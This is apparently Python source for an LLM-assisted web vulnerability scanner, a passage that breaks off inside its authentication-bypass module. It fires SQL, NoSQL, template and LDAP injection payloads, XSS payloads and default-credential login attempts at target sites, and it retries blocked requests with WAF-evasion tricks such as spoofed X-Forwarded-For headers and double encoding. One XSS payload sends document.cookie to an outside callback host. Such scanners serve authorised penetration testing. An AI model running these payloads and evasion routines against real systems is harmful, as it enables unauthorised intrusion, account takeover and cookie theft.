"""Analysis pipeline — vulnerability testing modules that probe the target for security weaknesses.

Each test module targets a specific vulnerability class (injection, XSS, auth bypass, etc.)
and feeds results through LLM-assisted evaluation for intelligent confirmation.
"""

import re
import json
import time
import asyncio
import traceback
import httpx

from engine.helpers import _extract_json, _extract_json_array, IMPACT_MULTIPLIERS
from engine.llm_gateway import invoke_fast_model, invoke_deep_model
from engine.realtime_publisher import broadcast_event
from engine.assessment_state import AssessmentContext, _emit_worker_message
from engine.surface_mapper import ExposureMap


def _build_request_meta(content_type: str, param_name: str = "", full_body: dict | None = None,
                        headers: dict | None = None) -> dict:
    """Build a request_meta dict for vuln records so verification can replay the original request shape."""
    return {
        "content_type": content_type,  # "json", "form", or "params"
        "param_name": param_name,
        "full_body": full_body or {},
        "headers": headers or {},
    }


async def _run_test_module(name: str, fn, attack_surface, state, scan_id, target_url, email):
    """Orchestrate a single test module — handles lifecycle logging, progress tracking, and error handling."""
    agent_name = f"{name} Analyzer"
    start_ts = time.time()

    # Estimate number of test cases depending on the module type
    ep_count = len(attack_surface.endpoints)
    form_count = len(attack_surface.forms)
    test_estimates = {
        "Injection": form_count * 4 + len(attack_surface.api_routes) * 2 + form_count * 2,
        "XSS": ep_count * 4 + form_count * 2 + 10,
        "Auth": len(attack_surface.auth_flows) * 8 + len(attack_surface.auth_flows),
        "SSRF": ep_count * 12,
        "IDOR": ep_count * 4 + len(attack_surface.api_routes) * 2,
        "Architecture": 1,
        "Open Redirect": ep_count * 6,
        "XXE": ep_count * 4,
        "Prototype Pollution": len(attack_surface.api_routes) * 5,
    }
    est_tests = max(test_estimates.get(name, ep_count), 1)

    await broadcast_event(scan_id, "analyzer_started", {
        "analyzer": name,
        "estimatedTests": est_tests,
        "endpointCount": ep_count,
    }, time.time() * 1000)
    await broadcast_event(scan_id, "agent_thought", {
        "thought": f"[{name}] Initiating analysis — probing {est_tests} attack vectors"
    }, time.time() * 1000)
    await _emit_worker_message(scan_id, agent_name, "Recon",
        f"Attack surface received. Starting {name.lower()} testing phase.", "request")

    issues_before = len(state.validated_issues)
    try:
        await fn(attack_surface, state, scan_id, target_url, email)
        issues_found = len(state.validated_issues) - issues_before
        duration = round(time.time() - start_ts, 1)

        await broadcast_event(scan_id, "analyzer_complete", {
            "analyzer": name,
            "vulnsFound": issues_found,
            "duration": duration,
        }, time.time() * 1000)
        await _emit_worker_message(scan_id, agent_name, "Report Agent",
            f"{name} testing finished. Discovered {issues_found} issue(s) in {duration}s.", "finding")
        await broadcast_event(scan_id, "agent_thought", {
            "thought": f"[{name}] Testing concluded — {issues_found} finding(s) in {duration}s"
        }, time.time() * 1000)
    except Exception as e:
        print(f"[{name}-error] {e}")
        traceback.print_exc()
        duration = round(time.time() - start_ts, 1)
        await broadcast_event(scan_id, "analyzer_complete", {
            "analyzer": name,
            "vulnsFound": 0,
            "duration": duration,
            "error": str(e)[:100],
        }, time.time() * 1000)
        await broadcast_event(scan_id, "agent_thought", {
            "thought": f"[{name}] Testing error encountered: {str(e)[:100]}"
        }, time.time() * 1000)


async def _waf_bypass(scan_id: str, client: httpx.AsyncClient, endpoint: str, full_url: str,
                      method: str, original_payload: str, category: str, state: AssessmentContext):
    """Attempt to circumvent WAF protections when a 403 response is received, using various evasion strategies."""
    await broadcast_event(scan_id, "waf_detected", {
        "endpoint": endpoint, "method": method, "category": category,
    }, time.time() * 1000)

    from urllib.parse import quote

    techniques = [
        # IP spoofing headers
        ("header_xff", {"X-Forwarded-For": "127.0.0.1", "X-Originating-IP": "127.0.0.1"}, original_payload, method),
        ("header_xorigurl", {"X-Original-URL": endpoint, "X-Rewrite-URL": endpoint}, original_payload, method),
        # Single URL encoding
        ("url_encode", {}, quote(original_payload), method),
        # Double URL encoding
        ("double_encode", {}, quote(quote(original_payload)), method),
        # HTTP method swapping
        ("method_switch", {}, original_payload, "PUT" if method == "POST" else "POST"),
        # Path normalization tricks
        ("path_double_slash", {}, original_payload, method),
        ("path_dot_segment", {}, original_payload, method),
    ]

    for technique_name, extra_headers, payload, req_method in techniques:
        try:
            headers = {"User-Agent": "Mozilla/5.0 Phantom/1.0"}
            headers.update(extra_headers)

            target = full_url
            if technique_name == "path_double_slash":
                target = full_url.replace("://", "://PLACEHOLDER", 1).replace("/", "//", 1).replace("://PLACEHOLDER", "://", 1)
            elif technique_name == "path_dot_segment":
                target = full_url + "/..;/" + endpoint.lstrip("/")

            if req_method.upper() in ("POST", "PUT", "PATCH"):
                resp = await client.request(req_method, target, data={"payload": payload}, headers=headers, timeout=10)
            else:
                resp = await client.request(req_method, target, params={"q": payload}, headers=headers, timeout=10)

            success = resp.status_code != 403
            await broadcast_event(scan_id, "waf_bypass_attempt", {
                "technique": technique_name, "status": resp.status_code, "success": success,
                "endpoint": endpoint, "category": category,
            }, time.time() * 1000)

            if success:
                return resp
        except Exception:
            continue

    return None


async def _emit_attempt(scan_id: str, endpoint: str, method: str, vuln_type: str, payload: str):
    """Push an exploit attempt event to the real-time stream."""
    await broadcast_event(scan_id, "exploit_attempt", {
        "endpoint": endpoint,
        "method": method,
        "vulnType": vuln_type,
        "payload": str(payload)[:200],
    }, time.time() * 1000)


async def _emit_http_request(scan_id: str, method: str, endpoint: str, status: int, duration_ms: float, analyzer: str, anomaly: str = ""):
    """Push an HTTP request event for rendering in the network waterfall view."""
    await broadcast_event(scan_id, "http_request", {
        "method": method,
        "endpoint": endpoint,
        "status": status,
        "durationMs": round(duration_ms),
        "analyzer": analyzer,
        "anomaly": anomaly,
    }, time.time() * 1000)


def _prioritize_results(results: list) -> list:
    """Score and sort test results so the most anomalous ones survive truncation."""
    _error_keywords = ["error", "exception", "stack trace", "traceback", "syntax", "unexpected",
                       "denied", "forbidden", "internal server"]
    _sensitive_fields = ["email", "username", "phone", "password", "token", "ssn", "secret", "credit"]

    def _score(r: dict) -> int:
        s = 0
        status = r.get("status", 0)
        body = str(r.get("body_snippet", "")).lower()
        payload = str(r.get("payload", "")).lower()

        # 5xx server errors are high-value signals
        if 500 <= status < 600:
            s += 100
        # Auth token present in response
        if any(tok in body for tok in ["\"token\"", "\"access_token\"", "\"jwt\"", "bearer"]):
            s += 90
        # Payload reflected in body (XSS, SSTI)
        if r.get("payload_reflected") or (payload and payload[:30] in body):
            s += 80
        # Sensitive data fields in response
        if any(field in body for field in _sensitive_fields):
            s += 60
        # Unexpected 200 on injection payload
        if status == 200 and any(x in payload for x in ["or 1=1", "union select", "' --", "<script"]):
            s += 50
        # WAF signature (403) — worth keeping for bypass analysis
        if status == 403:
            s += 30
        # Error keywords in body
        for kw in _error_keywords:
            if kw in body:
                s += 20
                break
        # Timing anomalies
        diff_info = r.get("differential", {})
        if diff_info and diff_info.get("time_diff", 0) > 2.0:
            s += 70
        # Encoding differential
        if r.get("encoding_differential"):
            s += 60
        return s

    for r in results:
        r["_priority_score"] = _score(r)
    results.sort(key=lambda r: r["_priority_score"], reverse=True)
    # Strip internal score before sending to LLM
    for r in results:
        r.pop("_priority_score", None)
    return results


async def _llm_evaluate_results(scan_id: str, category: str, test_results: list, state: AssessmentContext, email: str):
    """Feed collected HTTP test data through the LLM to intelligently detect vulnerabilities from response patterns."""
    if not test_results:
        return

    # Stash unprocessed evidence for later report generation
    async with state._lock:
        state.raw_evidence.append({
            "category": category,
            "test_count": len(test_results),
            "results": test_results[:20],
        })

    # Prioritize results by anomaly score so the most interesting ones survive truncation
    test_results = _prioritize_results(test_results)
    results_str = json.dumps(test_results[:30], indent=2, default=str)[:12000]

    system = """You are a vulnerability detection engine for black-box security assessments.
Analyze the HTTP test results below. Look specifically for:
- Database error messages, stack traces, or leaked SQL/NoSQL error strings
- Unsanitized user input reflected in HTML context (possible XSS)
- Anomalous status codes (200 on auth bypass attempts, 500 on injection payloads)
- Response timing or size differences that suggest blind injection
- Leaked sensitive data (emails, tokens, internal paths)
- Missing security controls (absent rate limiting, weak authentication)
- SSRF indicators (internal IPs in responses, cloud metadata leakage)
- IDOR indicators (access to other users' resources via guessable identifiers)

Return ONLY a JSON array of confirmed vulnerabilities. Each entry must contain:
- vulnType: string (e.g. "SQL Injection", "Reflected XSS", "IDOR")
- severity: "critical" | "high" | "medium" | "low"
- endpoint: string (the tested URL path)
- method: "GET" | "POST"
- payload: string (the submitted input)
- proof: string (justification referencing concrete response data)
- cwe: string (e.g. "CWE-89")

Return [] if no vulnerabilities can be confirmed.
Be rigorous — only report issues with clear supporting evidence. Avoid guessing."""

    prompt = f"Evaluate these {category} test results from a black-box security assessment:\n\n{results_str}"

    try:
        await broadcast_event(scan_id, "claude_reasoning", {
            "analyzer": category,
            "phase": "analyzing",
            "message": f"LLM reviewing {len(test_results)} {category} test results...",
        }, time.time() * 1000)

        raw = await asyncio.to_thread(invoke_fast_model, prompt, system)

        # Surface any reasoning the model produced before the JSON array
        reasoning_text = raw.split("[")[0].strip() if "[" in raw else ""
        if reasoning_text and len(reasoning_text) > 20:
            await broadcast_event(scan_id, "claude_reasoning", {
                "analyzer": category,
                "phase": "reasoning",
                "message": reasoning_text[:500],
            }, time.time() * 1000)

        # Extract structured findings from model output
        vulns = _extract_json_array(raw)
        if not vulns:
            await broadcast_event(scan_id, "claude_reasoning", {
                "analyzer": category,
                "phase": "complete",
                "message": f"No issues confirmed during {category} evaluation.",
            }, time.time() * 1000)
            return
        if not isinstance(vulns, list):
            return

        await broadcast_event(scan_id, "claude_reasoning", {
            "analyzer": category,
            "phase": "complete",
            "message": f"LLM confirmed {len(vulns)} {category} finding(s)." if vulns else f"No {category} issues detected.",
            "findingCount": len(vulns),
        }, time.time() * 1000)

        for v in vulns:
            if not isinstance(v, dict):
                continue
            if not v.get("vulnType") or not v.get("endpoint"):
                continue
            await state.add_issue({
                "vulnType": v.get("vulnType", category),
                "category": category,
                "severity": v.get("severity", "medium"),
                "endpoint": v.get("endpoint", ""),
                "method": v.get("method", "GET"),
                "payload": v.get("payload", ""),
                "proof": v.get("proof", "AI-detected vulnerability"),
                "cwe": v.get("cwe", ""),
            }, email)

            await _emit_worker_message(scan_id, f"{category} Analyzer", "Report Agent",
                f"Verified {v.get('severity', 'medium').upper()} {v.get('vulnType', category)} at {v.get('endpoint', '?')}",
                "alert")

    except Exception as e:
        print(f"[llm-evaluate-{category}] Error: {e}")
        traceback.print_exc()


async def _test_query_manipulation(attack_surface: ExposureMap, state: AssessmentContext, scan_id: str, target_url: str, email: str):
    """Probe for SQL injection and command injection on POST endpoints and form submissions."""
    # Check intel board for credentials shared by other modules
    cred_intel = state.get_intel("credentials")
    if cred_intel:
        await broadcast_event(scan_id, "intel_consumed", {
            "consumer": "Injection", "intel_type": "credentials", "count": len(cred_intel)
        }, time.time() * 1000)

    payloads = [
        # Standard SQL Injection vectors
        ("' OR '1'='1", "SQL Injection"),
        ("' OR 1=1--", "SQL Injection"),
        ("1' AND '1'='1", "SQL Injection"),
        ("'; WAITFOR DELAY '0:0:3'--", "Blind SQL Injection"),
        # UNION-based extraction
        ("' UNION SELECT NULL,NULL,NULL--", "UNION SQL Injection"),
        ("' UNION SELECT 1,username,password FROM users--", "UNION SQL Injection"),
        ("1 UNION ALL SELECT NULL,@@version--", "UNION SQL Injection"),
        # Error-based extraction
        ("' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--", "Error-based SQL Injection"),
        ("' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--", "Error-based SQL Injection"),
        # NoSQL Injection vectors
        ('{"$gt":""}', "NoSQL Injection"),
        ('{"$ne":""}', "NoSQL Injection"),
        ('{"$regex":".*"}', "NoSQL Injection"),
        # Server-side template injection
        ("{{7*7}}", "Template Injection"),
        ("${7*7}", "Template Injection"),
        ("<%= 7*7 %>", "Template Injection"),
        ("#{7*7}", "Template Injection"),
        # LDAP Injection vectors
        ("*)(objectClass=*)", "LDAP Injection"),
        ("admin)(&)", "LDAP Injection"),
    ]

    # SSTI detection helper: check if "49" appears only when template syntax is used
    async def _check_ssti(client, url, payload, form_data, fields, method="POST"):
        """Compare SSTI payload response against inert baseline to filter static '49' occurrences."""
        if "7*7" not in payload:
            return False
        # Build baseline with inert expression that doesn't evaluate
        baseline_data = {}
        for f in fields:
            fname = f.get("name", "") if isinstance(f, dict) else str(f)
            baseline_data[fname] = "${7+0}" if "${" in payload else "{{7+0}}" if "{{" in payload else "7+0"
        try:
            if method == "POST":
                baseline_resp = await client.post(url, data=baseline_data, timeout=10)
            else:
                baseline_resp = await client.get(url, params=baseline_data, timeout=10)
            baseline_body = baseline_resp.text.lower()
            # If "49" appears in the baseline (inert) response, it's static content
            if "49" in baseline_body:
                return False
            # Now check the real payload response
            if method == "POST":
                real_resp = await client.post(url, data=form_data, timeout=10)
            else:
                real_resp = await client.get(url, params=form_data, timeout=10)
            return "49" in real_resp.text.lower()
        except Exception:
            return False

    sql_indicators = [
        "sql syntax", "mysql", "sqlite", "postgresql", "mariadb",
        "ora-", "unclosed quotation", "unexpected end", "syntax error",
        "sql error", "database error", "sequelize", "prisma",
        "typeorm", "sqlstate", "pg_", "relation \"",
        # NoSQL telltale signs
        "mongoerror", "bson", "mongo", "cast to objectid",
        # Template injection indicators (49 removed — matched too many static pages)
        "jinja2", "mako", "freemarker", "velocity", "thymeleaf",
        # LDAP telltale signs
        "ldap", "invalid dn", "distinguished name",
    ]

    test_results = []
    tests_run = 0

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:

        # Inject into form POST targets
        for form in attack_surface.forms:
            action = form.get("action", "")
            if not action:
                continue
            fields = form.get("fields", [])
            if not fields:
                continue

            full_url = action if action.startswith("http") else f"{target_url.rstrip('/')}{action}"

            for payload, vuln_type in payloads:
                await _emit_attempt(scan_id, action, "POST", vuln_type, payload)

                # Populate every field with the payload
                form_data = {}
                for f in fields:
                    fname = f.get("name", "") if isinstance(f, dict) else str(f)
                    form_data[fname] = payload

                try:
                    t_start = time.time()
                    resp = await client.post(full_url, data=form_data, timeout=10)
                    t_dur = (time.time() - t_start) * 1000
                    # Attempt WAF evasion on 403
                    if resp.status_code == 403:
                        bypass_resp = await _waf_bypass(scan_id, client, action, full_url, "POST", payload, "Injection", state)
                        if bypass_resp:
                            resp = bypass_resp
                            t_dur = 0
                    body = resp.text.lower()

                    anomaly = ""
                    if any(ind in body for ind in sql_indicators):
                        anomaly = "SQL error in response"
                    elif resp.status_code >= 500:
                        anomaly = f"Server error {resp.status_code}"
                    tests_run += 1
                    # Only stream HTTP events for anomalies or periodically
                    if anomaly or tests_run % 8 == 1:
                        await _emit_http_request(scan_id, "POST", action, resp.status_code, t_dur, "Injection", anomaly)
                    if tests_run % 5 == 0:
                        await broadcast_event(scan_id, "analyzer_progress", {
                            "analyzer": "Injection",
                            "testsRun": tests_run,
                            "vulnsFound": len(state.validated_issues),
                        }, time.time() * 1000)

                    test_results.append({
                        "endpoint": action, "method": "POST", "payload": payload,
                        "status": resp.status_code, "body_snippet": body[:500],
                        "content_type": resp.headers.get("content-type", ""),
                    })

                    if any(ind in body for ind in sql_indicators):
                        await state.add_issue({
                            "vulnType": vuln_type,
                            "severity": "critical",
                            "endpoint": action,
                            "method": "POST",
                            "payload": payload,
                            "proof": f"HTTP {resp.status_code} — database error string detected in response body",
                            "cwe": "CWE-89",
                            "request_meta": _build_request_meta("form", list(form_data.keys())[0] if form_data else "", form_data),
                        }, email)
                        break

                    # SSTI detection: check if template expression evaluates (49 appears only with payload)
                    if "7*7" in payload:
                        ssti_confirmed = await _check_ssti(client, full_url, payload, form_data, fields)
                        if ssti_confirmed:
                            await state.add_issue({
                                "vulnType": "Server-Side Template Injection",
                                "severity": "critical",
                                "endpoint": action,
                                "method": "POST",
                                "payload": payload,
                                "proof": f"Template expression {payload} evaluated to 49 (absent in baseline)",
                                "cwe": "CWE-1336",
                            }, email)
                            break

                    # Repeat with JSON content type
                    try:
                        resp2 = await client.post(full_url, json=form_data, timeout=10)
                        body2 = resp2.text.lower()

                        test_results.append({
                            "endpoint": action, "method": "POST (JSON)", "payload": payload,
                            "status": resp2.status_code, "body_snippet": body2[:500],
                            "content_type": resp2.headers.get("content-type", ""),
                        })

                        if any(ind in body2 for ind in sql_indicators):
                            await state.add_issue({
                                "vulnType": vuln_type,
                                "severity": "critical",
                                "endpoint": action,
                                "method": "POST",
                                "payload": payload,
                                "proof": f"HTTP {resp2.status_code} — database error string found in JSON response",
                                "cwe": "CWE-89",
                                "request_meta": _build_request_meta("json", list(form_data.keys())[0] if form_data else "", form_data),
                            }, email)
                            break
                    except Exception:
                        pass

                except Exception:
                    continue

        # Time-based differential analysis — compare response timing
        timing_payloads = [
            ("1' AND SLEEP(3)--", "Time-based Blind SQL Injection"),
            ("1'; WAITFOR DELAY '0:0:3'--", "Time-based Blind SQL Injection"),
        ]

        for form in attack_surface.forms[:5]:
            action = form.get("action", "")
            fields = form.get("fields", [])
            if not action or not fields:
                continue

            full_url = action if action.startswith("http") else f"{target_url.rstrip('/')}{action}"

            # Establish a baseline with benign values
            baseline_data = {}
            for f in fields:
                fname = f.get("name", "") if isinstance(f, dict) else str(f)
                ftype = f.get("type", "text") if isinstance(f, dict) else "text"
                if "email" in fname.lower():
                    baseline_data[fname] = "test@example.com"
                elif "pass" in fname.lower():
                    baseline_data[fname] = "TestPass123"
                else:
                    baseline_data[fname] = "testvalue"

            try:
                t0 = time.time()
                baseline_resp = await client.post(full_url, data=baseline_data, timeout=10)
                baseline_time = time.time() - t0
                baseline_size = len(baseline_resp.text)

                for payload, vuln_type in timing_payloads:
                    inject_data = {k: payload for k in baseline_data}
                    await _emit_attempt(scan_id, action, "POST", vuln_type, payload)

                    t0 = time.time()
                    inject_resp = await client.post(full_url, data=inject_data, timeout=15)
                    inject_time = time.time() - t0
                    inject_size = len(inject_resp.text)

                    time_diff = inject_time - baseline_time
                    anomaly = f"Timing anomaly: {time_diff:.1f}s delay" if time_diff > 2.0 else ""
                    # Only broadcast timing events with anomalies
                    if anomaly:
                        await _emit_http_request(scan_id, "POST", action, inject_resp.status_code, inject_time * 1000, "Injection", anomaly)
                    size_diff_pct = abs(inject_size - baseline_size) / max(baseline_size, 1) * 100

                    test_results.append({
                        "endpoint": action, "method": "POST", "payload": payload,
                        "status": inject_resp.status_code,
                        "body_snippet": inject_resp.text[:500],
                        "differential": {
                            "baseline_time": round(baseline_time, 2),
                            "inject_time": round(inject_time, 2),
                            "time_diff": round(time_diff, 2),
                            "baseline_size": baseline_size,
                            "inject_size": inject_size,
                            "size_diff_pct": round(size_diff_pct, 1),
                        },
                    })

                    # Significant delay (>2.5s) strongly indicates time-based blind SQLi
                    if time_diff > 2.5:
                        await state.add_issue({
                            "vulnType": vuln_type,
                            "severity": "critical",
                            "endpoint": action,
                            "method": "POST",
                            "payload": payload,
                            "proof": f"Response delayed by {time_diff:.1f}s (baseline: {baseline_time:.1f}s, injected: {inject_time:.1f}s)",
                            "cwe": "CWE-89",
                        }, email)
                        break
            except Exception:
                continue

        # Probe API routes via GET parameters
        for route in attack_surface.api_routes:
            path = route.get("path", "")
            if not path:
                continue
            full_url = f"{target_url.rstrip('/')}{path}"

            for payload, vuln_type in payloads[:2]:
                await _emit_attempt(scan_id, path, "GET", vuln_type, payload)
                try:
                    resp = await client.get(full_url, params={"id": payload, "q": payload}, timeout=10)
                    body = resp.text.lower()

                    test_results.append({
                        "endpoint": path, "method": "GET", "payload": payload,
                        "status": resp.status_code, "body_snippet": body[:500],
                        "content_type": resp.headers.get("content-type", ""),
                    })

                    if any(ind in body for ind in sql_indicators):
                        await state.add_issue({
                            "vulnType": vuln_type,
                            "severity": "critical",
                            "endpoint": path,
                            "method": "GET",
                            "payload": payload,
                            "proof": f"HTTP {resp.status_code} — database error indicator in response",
                            "cwe": "CWE-89",
                        }, email)
                        break
                except Exception:
                    continue

        # When no forms are available, try JSON injection against API endpoints directly
        if not attack_surface.forms:
            api_endpoints = [ep for ep in attack_surface.endpoints
                            if re.match(r'^/(api|rest|v\d+)/', ep.get("path", ""))]
            # Include endpoints returning JSON content
            for ep in attack_surface.endpoints:
                if "application/json" in ep.get("contentType", "") and ep not in api_endpoints:
                    api_endpoints.append(ep)

            common_field_sets = [
                ["email", "password"],
                ["username", "password"],
                ["q"], ["search"], ["id"],
            ]

            for ep in api_endpoints[:20]:
                path = ep.get("path", "/")
                full_url = f"{target_url.rstrip('/')}{path}"

                for payload, vuln_type in payloads[:2]:
                    for field_set in common_field_sets[:3]:
                        json_data = {f: payload for f in field_set}
                        await _emit_attempt(scan_id, path, "POST", vuln_type, payload)
                        try:
                            t_start = time.time()
                            resp = await client.post(full_url, json=json_data, timeout=10)
                            t_dur = (time.time() - t_start) * 1000
                            body = resp.text.lower()
                            tests_run += 1

                            anomaly = ""
                            if any(ind in body for ind in sql_indicators):
                                anomaly = "SQL error in response"
                            elif resp.status_code >= 500:
                                anomaly = f"Server error {resp.status_code}"

                            if anomaly:
                                await _emit_http_request(scan_id, "POST", path, resp.status_code, t_dur, "Injection", anomaly)

                            test_results.append({
                                "endpoint": path, "method": "POST (JSON)", "payload": payload,
                                "status": resp.status_code, "body_snippet": body[:500],
                                "content_type": resp.headers.get("content-type", ""),
                                "fields_tested": field_set,
                            })

                            if any(ind in body for ind in sql_indicators):
                                await state.add_issue({
                                    "vulnType": vuln_type,
                                    "severity": "critical",
                                    "endpoint": path,
                                    "method": "POST",
                                    "payload": f"{json.dumps(json_data)}",
                                    "proof": f"HTTP {resp.status_code} — database error string found in JSON API response",
                                    "cwe": "CWE-89",
                                }, email)
                                break
                        except Exception:
                            continue

    # Run LLM-assisted evaluation on all gathered results
    await _llm_evaluate_results(scan_id, "Injection", test_results, state, email)


async def _test_script_injection(attack_surface: ExposureMap, state: AssessmentContext, scan_id: str, target_url: str, email: str):
    """Probe for cross-site scripting. Confirms only when payload appears unsanitized in an HTML context."""
    payloads = [
        # Classic vectors
        '<script>alert(1)</script>',
        '"><img src=x onerror=alert(1)>',
        '<svg/onload=alert(1)>',
        "'-alert(1)-'",
        # Polyglot XSS (bypasses many filters simultaneously)
        "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%%0telerik%%0calert(1)//';alert(1)//\";alert(1)//-->]<svg/onload=alert()>",
        # Event handler based
        '" onfocus="alert(1)" autofocus="',
        '" onmouseover="alert(1)" style="position:fixed;width:100%;height:100%"',
        '<details open ontoggle=alert(1)>',
        '<body onload=alert(1)>',
        # Filter evasion techniques
        '<img src=x onerror=alert`1`>',
        '<svg><animate onbegin=alert(1) attributeName=x>',
        '<math><mi//xlink:href="data:x,<script>alert(1)</script>">',
        # DOM-based XSS probes
        'javascript:alert(document.domain)',
        '<img src=x onerror=fetch(`https://phantom.callback/${document.cookie}`)>',
        # Encoding variants
        '&#60;script&#62;alert(1)&#60;/script&#62;',
        '%3Cscript%3Ealert(1)%3C/script%3E',
    ]

    test_results = []
    xss_tests_run = 0

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
        tested = set()

        for ep in attack_surface.endpoints:
            path = ep.get("path", "/")
            if path in tested:
                continue
            tested.add(path)

            full_url = f"{target_url.rstrip('/')}{path}"

            for payload in payloads:
                await _emit_attempt(scan_id, path, "GET", "XSS", payload)
                try:
                    t_start = time.time()
                    # Inject into several commonly used parameter names
                    xss_params = {"q": payload, "search": payload, "query": payload,
                                  "input": payload, "name": payload, "comment": payload,
                                  "message": payload, "text": payload, "value": payload}
                    resp = await client.get(full_url, params=xss_params, timeout=10)
                    t_dur = (time.time() - t_start) * 1000
                    # Try WAF bypass on 403
                    if resp.status_code == 403:
                        bypass_resp = await _waf_bypass(scan_id, client, path, full_url, "GET", payload, "XSS", state)
                        if bypass_resp:
                            resp = bypass_resp
                            t_dur = 0
                    ct = resp.headers.get("content-type", "")

                    anomaly = "Payload reflected!" if payload in resp.text and "text/html" in ct else ""
                    xss_tests_run += 1
                    # Stream HTTP events for anomalies or at regular intervals
                    if anomaly or xss_tests_run % 10 == 1:
                        await _emit_http_request(scan_id, "GET", path, resp.status_code, t_dur, "XSS", anomaly)
                    if xss_tests_run % 8 == 0:
                        await broadcast_event(scan_id, "analyzer_progress", {
                            "analyzer": "XSS",
                            "testsRun": xss_tests_run,
                            "vulnsFound": len(state.validated_issues),
                        }, time.time() * 1000)

                    test_results.append({
                        "endpoint": path, "method": "GET", "payload": payload,
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                        "content_type": ct,
                        "payload_reflected": payload in resp.text,
                    })

                    if "text/html" in ct and payload in resp.text:
                        await state.add_issue({
                            "vulnType": "Reflected XSS",
                            "severity": "high",
                            "endpoint": path,
                            "method": "GET",
                            "payload": payload,
                            "proof": f"Payload rendered without escaping in HTML response (HTTP {resp.status_code})",
                            "cwe": "CWE-79",
                            "request_meta": _build_request_meta("params", "q", {"q": payload}),
                        }, email)
                        break
                except Exception:
                    continue

        # Encoding differential — compare raw vs HTML-encoded reflection behavior
        encoding_tests = [
            ('<img src=x onerror=alert(1)>', '&lt;img src=x onerror=alert(1)&gt;'),
        ]
        for raw_payload, encoded_payload in encoding_tests:
            for ep in list(tested)[:10]:
                full_url = f"{target_url.rstrip('/')}{ep}"
                try:
                    raw_resp = await client.get(full_url, params={"q": raw_payload}, timeout=10)
                    enc_resp = await client.get(full_url, params={"q": encoded_payload}, timeout=10)

                    raw_reflected = raw_payload in raw_resp.text
                    enc_reflected = encoded_payload in enc_resp.text

                    if raw_reflected and not enc_reflected:
                        test_results.append({
                            "endpoint": ep, "method": "GET",
                            "payload": raw_payload,
                            "status": raw_resp.status_code,
                            "body_snippet": raw_resp.text[:500],
                            "encoding_differential": True,
                            "raw_reflected": True,
                            "encoded_reflected": False,
                        })
                except Exception:
                    continue

        # Inject into form submissions
        for form in attack_surface.forms:
            action = form.get("action", "")
            fields = form.get("fields", [])
            if not action or not fields:
                continue

            full_url = action if action.startswith("http") else f"{target_url.rstrip('/')}{action}"
            method = form.get("method", "POST").upper()

            for payload in payloads[:2]:
                await _emit_attempt(scan_id, action, method, "Stored XSS", payload)
                form_data = {(f.get("name") if isinstance(f, dict) else str(f)): payload for f in fields}
                try:
                    if method == "POST":
                        resp = await client.post(full_url, data=form_data, timeout=10)
                    else:
                        resp = await client.get(full_url, params=form_data, timeout=10)

                    test_results.append({
                        "endpoint": action, "method": method, "payload": payload,
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                        "content_type": resp.headers.get("content-type", ""),
                        "payload_reflected": payload in resp.text,
                    })

                    if "text/html" in resp.headers.get("content-type", "") and payload in resp.text:
                        await state.add_issue({
                            "vulnType": "XSS via Form",
                            "severity": "high",
                            "endpoint": action,
                            "method": method,
                            "payload": payload,
                            "proof": f"Payload reflected without sanitization after form submission",
                            "cwe": "CWE-79",
                        }, email)
                        break
                except Exception:
                    continue

        # Probe API endpoints for stored XSS via JSON body
        api_endpoints = [ep for ep in attack_surface.endpoints
                        if re.match(r'^/(api|rest|v\d+)/', ep.get("path", ""))]
        for ep in api_endpoints[:15]:
            path = ep.get("path", "/")
            full_url = f"{target_url.rstrip('/')}{path}"
            xss_payload = payloads[0]  # <script>alert(1)</script>

            # Submit XSS payloads in typical user-content fields
            for field_name in ["comment", "review", "message", "feedback", "name", "body", "text"]:
                try:
                    resp = await client.post(full_url, json={field_name: xss_payload}, timeout=10)
                    xss_tests_run += 1

                    test_results.append({
                        "endpoint": path, "method": "POST (JSON)", "payload": xss_payload,
                        "status": resp.status_code,
                        "body_snippet": resp.text[:500],
                        "content_type": resp.headers.get("content-type", ""),
                        "field": field_name,
                        "payload_reflected": xss_payload in resp.text,
                    })

                    if xss_payload in resp.text:
                        await state.add_issue({
                            "vulnType": "Stored XSS via API",
                            "severity": "high",
                            "endpoint": path,
                            "method": "POST",
                            "payload": f'{{"{field_name}": "{xss_payload}"}}',
                            "proof": f"XSS payload persisted and reflected through API (HTTP {resp.status_code})",
                            "cwe": "CWE-79",
                        }, email)
                        break
                except Exception:
                    continue

    # Run LLM-assisted evaluation
    await _llm_evaluate_results(scan_id, "XSS", test_results, state, email)


async def _test_auth_bypass(attack_surface: ExposureMap, state: AssessmentContext, scan_id: str, target_url: str, email: str):
    """Probe authentication endpoints for default credentials and missing protections."""
    test_results = []

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:

        for flow in attack_surface.auth_flows:
            endpoint = flow.get("endpoint", "")
            if not endpoint:
                continue
            full_url = endpoint if endpoint.startswith("http") else f"{target_url.rstrip('/')}{endpoint}"
            fields = flow.get("fields", [])

            # Try common default and weak credential pairs
            weak_creds = [
                {"email": "admin@admin.com", "password": "admin123"},
                {"email": "admin", "password": "admin"},
                {"email": "test@test.com", "password": "test"},
                {"email": "admin@example.com", "password": "password"},
                {"email": "admin@juice-sh.op", "password": "admin123"},
                {"email": "admin@juice-sh.op", "password": "admin1"},
                {"email": "jim@juice-sh.op", "password": "ncc-1701"},
                {"email": "user@example.com", "password": "password123"},
                {"email": "admin", "password": "admin123"},
                {"email": "root", "password": "root"},
                {"email": "administrator", "password": "administrator"},
            ]

            for creds in weak_creds:
                await _emit_attempt(scan_id, endpoint, "POST", "Weak Credentials", json.dumps(creds))
                try:
                    # Submit as both form-encoded and JSON
                    for content_fn in [
                        lambda: client.post(full_url, data=creds, timeout=10),
                        lambda: client.post(full_url, json=creds, timeout=10),
                    ]:
                        t_start = time.time()
                        resp = await content_fn()
                        t_dur = (time.time() - t_start) * 1000
                        # Try WAF evasion on 403
                        if resp.status_code == 403:
